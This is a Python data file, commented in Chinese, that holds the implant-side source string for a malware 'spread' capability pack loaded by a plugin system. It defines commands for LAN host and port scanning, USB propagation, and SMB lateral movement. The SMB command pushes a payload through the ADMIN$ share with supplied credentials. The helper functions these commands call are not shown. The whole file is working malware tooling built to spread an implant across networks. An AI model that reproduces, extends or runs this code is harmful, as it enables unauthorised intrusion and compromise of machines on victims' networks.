# -*- coding: utf-8 -*-
"""能力包 spread 的植入体侧源码字符串（数据文件，由 plugins.py 引用）。"""

# ---------------------------------------------------------------- 横向传播 --
_PACK_SPREAD = r'''
import os, socket, struct, threading, subprocess, shutil

def _lan(ex, args, emit):
    from . import ops  # 本体自带
    cidr = args.get("cidr") or None
    timeout = float(args.get("timeout") or 0.6)
    res = ops.lan_scan(cidr=cidr, timeout=timeout)
    lines = ["本机 %s  网段 %s  存活 %d 台"
             % (res["local_ip"], res["segment"], len(res["hosts"])), ""]
    for h in res["hosts"]:
        lines.append("%-15s  开放: %s"
                     % (h["ip"], ",".join(str(p) for p in h["ports"])))
    emit(("\n".join(lines) + "\n").encode())


def _usb(ex, args, emit):
    from . import ops
    msg = ops.usb_spread(poll=int(args.get("poll") or 30))
    emit((msg + "\n").encode())


def _smb(ex, args, emit):
    from . import ops
    host = args.get("host")
    if not host:
        emit("缺少 host=<IP>\n".encode(), status=3)
        return
    res = ops.smb_lateral(host, user=args.get("user", ""),
                          password=args.get("pass", ""),
                          payload=args.get("payload") or None,
                          share=args.get("share") or "ADMIN$")
    lines = ["SMB 横向 %s -> %s" % (host, "成功" if res["ok"] else "失败")]
    for name, rc, out in res["steps"]:
        lines.append("  [%s] rc=%s %s" % (name, rc, out))
    emit(("\n".join(lines) + "\n").encode(), status=0 if res["ok"] else 3)


COMMANDS = {"lan": _lan, "usb": _usb, "smb": _smb}
'''
